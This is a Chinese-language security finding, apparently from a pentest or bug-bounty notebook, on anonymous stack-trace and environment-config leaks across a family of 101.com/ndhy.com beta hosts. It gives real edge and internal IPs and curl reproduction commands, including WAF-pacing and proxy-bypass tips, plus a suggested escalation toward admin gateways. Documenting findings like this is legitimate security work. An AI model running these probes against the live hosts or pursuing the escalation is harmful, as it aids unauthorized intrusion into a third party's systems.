# 101.com beta 第三方登录/代理主机族：匿名 Java 栈 + 119KB 环境配置泄露

## 结论

预发布 beta 的第三方登录/代理主机族（`*.beta.cn.ndhy.com`）存在两层问题叠加：

1. **DNS 与真实边缘错配**：这些 Host 的 A 记录指向 `43.132.195.205`，但那台边缘没有它们的 route
   （全部 `404 / 48B {"message":"no Route matched with those values"}`）；真实路由在另一台边缘
   `118.196.14.93`。只打 DNS 会得出「主机不存在」的错误结论。
2. **真实边缘上匿名可达**：同族 10 台主机中 8 台在零凭据 GET 下可达。
   - 7 台（binhai-integration / cljxx-authentication / ryb-third-auth-proxy /
     sinawb-third-auth-proxy / shop2 / third-login-uc / hn-changyuan）任意未匹配路径
     即回吐完整 Spring / Spring Security / gaea / UC-SDK 调用栈与应用内部实现类名，
     并在 `host_id` / `request_id` 中泄露上游实例内网 IP：
     `10.136.2.75` / `10.136.18.214` / `10.136.12.111` / `10.136.11.144` /
     `10.136.8.164` / `10.136.24.199`（另 `10.136.12.111` 同批）。
   - 2 台（binhai-integration / cljxx-authentication）把 `/$gaea/js-conf` 以 200 匿名吐出：
     119,246B / 119,195B，分别 1658 / 1657 个键、656 / 655 个不同内部主机，
     含 `admin-gateway.beta.101.com`、`uc-gateway.beta.101.com`、`x-admin.beta.101.com`、
     `auth-third-beta.101.com`、`third-auth-proxy.beta.101.com`、
     `edu-admin-gateway` / `admin-api` / `manage-api` / `processor` / `proxy` / `service`
     等管理/认证网关坐标。

配置中**未含** password / secret / access_key / private_key / jdbc / mysql / redis /
smtp / aes 等凭据（正则 0 命中），因此定级 **info-expose / medium**：
拿到的是内网拓扑、实例 IP、框架与过滤器版本、管理面坐标，不等于拿到权限。

## 前置条件

- 能访问真实边缘 `118.196.14.93:443`（普通公网出口即可）。
- 本机若有 mitm / 企业代理，必须 `--noproxy '*'`；否则 CONNECT 隧道下常见 502 或空包假阴性。
- 必须 `--resolve <host>:443:118.196.14.93` 固定 IP，SNI 保持为 Host。
- 无需 Authorization / Cookie / sdp-app-id。只发 GET、只读、间隔 ≥4s（前置阿里云 WAF 会因频率给 410/405）。

## 复现

```bash
H=binhai-integration.beta.cn.ndhy.com
IP=118.196.14.93

# 0a) 看 DNS 指向（本例 43.132.195.205）
getent ahostsv4 "$H"

# 0b) 打 DNS 指向的边缘 → Kong 无该 vhost route
curl -sk --noproxy '*' -m 20 --resolve "$H:443:43.132.195.205" \
  "https://$H/" -w '\n%{http_code} %{size_download}\n'
#   → 404, 48B, {"message":"no Route matched with those values"}
#   注意：这不能证明主机不存在，只证明该边缘没有它

# 0c) 换真实边缘（同集群已知可用边缘 IP）
curl -sk --noproxy '*' -m 20 --resolve "$H:443:$IP" \
  "https://$H/" -w '\n%{http_code} %{size_download}\n'

# 1) 主判据 A：匿名 GET 根路径 → 404 回完整 Java 栈 + 内网 IP
curl -sk --noproxy '*' -m 20 --resolve "$H:443:$IP" \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36' \
  "https://$H/" -o out_root.json -w '%{http_code} %{size_download}\n'
#   本例：404 / 15552B
#   {"host_id":"binhai-integration.beta.cn.ndhy.com",
#    "request_id":"binhai-integration-10.136.2.75^1785469291477^160760",
#    "code":"WAF/URI_NOT_FOUND",
#    "detail":"Message:No handler found for GET / ... Stack trace: ...
#              org.springframework.web.servlet.NoHandlerFoundException ...
#              com.nd.gaea.rest.filter / com.nd.gaea.waf.sso /
#              com.nd.uc.sdk.filter / com.elearningfit.filter / com.nd.im.agent.filter ..."}

# 2) 主判据 B：匿名读 119KB 级环境配置（$ 必须转义）
curl -sk --noproxy '*' -m 20 --resolve "$H:443:$IP" \
  "https://$H/\$gaea/js-conf" -o out_jsconf.js -w '%{http_code} %{size_download}\n'
#   本例：200 / 119246B，body 以 var gaea_js_config = { 开头
#   含 "admin-gateway.url":"https://admin-gateway.beta.101.com",
#      "uc-gateway.url":"https://uc-gateway.beta.101.com",
#      "elearning.uc.auth-third.url":"https://auth-third-beta.101.com", ...

# 2b) 统计键数 / 内部主机数，并做凭据关键词体检
python3 - <<'PY'
import json,re
s=open('out_jsconf.js',encoding='utf-8',errors='ignore').read()
d=json.loads(re.search(r'\{.*\}',s,re.S).group(0))
print('keys',len(d))
bad=[k for k in d if re.search(r'password|secret|access_key|private_key|jdbc|mysql|redis|smtp|aes',k,re.I)]
print('cred-like keys',bad)
PY

# 3) 第二台主机（403 变体同样带全栈）
H=cljxx-authentication.beta.cn.ndhy.com
curl -sk --noproxy '*' -m 20 --resolve "$H:443:$IP" "https://$H/" -o out_cljxx.json -w '%{http_code} %{size_download}\n'
#   → 403 / 11216B，WAF/ACCESS_DENIED + Spring Security AccessDeniedException 全栈
curl -sk --noproxy '*' -m 20 --resolve "$H:443:$IP" "https://$H/\$gaea/js-conf" -o out_cljxx.js -w '%{http_code} %{size_download}\n'
#   → 200 / 119195B（1657 键 / 655 主机）

# 4) 横向确认主机族（不是单机个例）
for h in binhai-integration cljxx-authentication ryb-third-auth-proxy sinawb-third-auth-proxy shop2 third-login-uc hn-changyuan; do
  d="$h.beta.cn.ndhy.com"
  printf '%-42s ' "$d"
  curl -sk --noproxy '*' -m 20 --resolve "$d:443:$IP" "https://$d/" -o "r_$h.out" -w '%{http_code} %{size_download}\n'
  sleep 4.5
  grep -oE '10\.136\.[0-9]+\.[0-9]+' "r_$h.out" | head -1
done
#   ryb        404 / 9233B  10.136.18.214
#   sinawb     404 / 9242B  10.136.12.111
#   shop2      200 / 11B    hello world，request_id 泄露 10.136.11.144
#   third-login-uc 200 / 11B hello world，泄露 10.136.8.164
#   hn-changyuan   200 / 11B hello world，泄露 10.136.24.199

# 5) 可选：探登录 handler（只判存在性，不发起真实 OAuth）
curl -sk --noproxy '*' -m 20 --resolve "$H:443:$IP" "https://$H/v1.1/efuzhoubinhai" -w '\n%{http_code}\n'
#   binhai / cljxx → 403 WAF/ACCESS_DENIED + Spring Security 栈
#   ryb /v1.1/ryb、sinawb /v1.1/sinawb → 404 NoHandlerFound
#   均无 302 到任何真实 OAuth 提供方 ⇒ 未取得令牌
```

## 判据

任一成立即确认：

- a) body 含 `Stack trace` 且出现 `org.springframework.*` / `com.nd.*` / 应用自有包类名与行号；
- b) `host_id` / `request_id` 中出现内网 IP（10.x / 172.16-31.x / 192.168.x）；
- c) `GET /$gaea/js-conf` 返回 200 且 body 为 `gaea_js_config`，含 ≥100 个内部主机；
- d) 同族多台 Host 在同一 IP 上重复命中 a/b/c 之一 ⇒ 判为**主机族级配置缺陷**，不是单机个例。

## 常见失败原因

1. 只打了 DNS 解析出的 IP → 全是 48B `no Route matched`，误判「主机不存在」。需先找真实边缘
   （同集群其它 vhost 的 CNAME/A 记录、证书 SAN、已知可用边缘 IP）。
2. 走平台/企业 CONNECT 代理 → 502 或空包（假阴性）。换能直连的 VPS 出口 + `--noproxy '*'`。
3. 忘记 `--resolve` 或改了 SNI → 落到默认站点 / Kong 默认路由。
4. 请求过密 → 前置阿里云 WAF 返 410/405 并丢弃 Host；降到 ≥4s、只用 GET。
5. `$gaea` 的 `$` 未转义被 shell 吃掉 → 请求退化成 `//gaea/js-conf`；用单引号或 `\$`。

## 危害边界（本次已核实）

- 已达成：内网拓扑、实例 IP、过滤器链与框架版本、管理与认证网关坐标 —— info-expose / medium，
  可作为后续横向与准入面测试的输入。
- 未达成：未取得令牌（登录 handler 被 WAF / Spring Security 拦或无 handler）、未登录后台、
  未命令执行、未读写数据库；js-conf 内凭据类关键词 0 命中。
- 升级方向（未验证，勿当结论）：拿 js-conf 里的 `admin-gateway` / `x-admin` / `auth-third` 坐标，
  按 uc-gateway 匿名面的口径测同一 SDP 数据面准入（参见 id=672），但需先确认出口 IP 在准入名单内。
- 证伪条件：若 `118.196.14.93` 上这些 Host 的匿名 GET 不再返回 Stack trace、或 js-conf 需要任何
  认证，则本结论不成立。

## 与既有条目的关系

- id=714（`101com-beta-preprod-spring-anon-stacktrace-filterchain-discl`）讲的是
  `43.132.195.205` 上 `*.beta.101.com` 单机栈泄露，js-conf 只作为指纹探测；
  本条是**新主机族（*.beta.cn.ndhy.com）+ 新边缘（118.196.14.93）+ 119KB 级环境配置批量泄露**，
  不重复。
- id=711（negative）记录了同批候选 vhost 在 43.132.195.205 上全落 Kong 404 —— 与本条的
  「DNS 错配、真实边缘另在 118.196.14.93」互为补充，复测时先读它避免在错边缘反复判死。
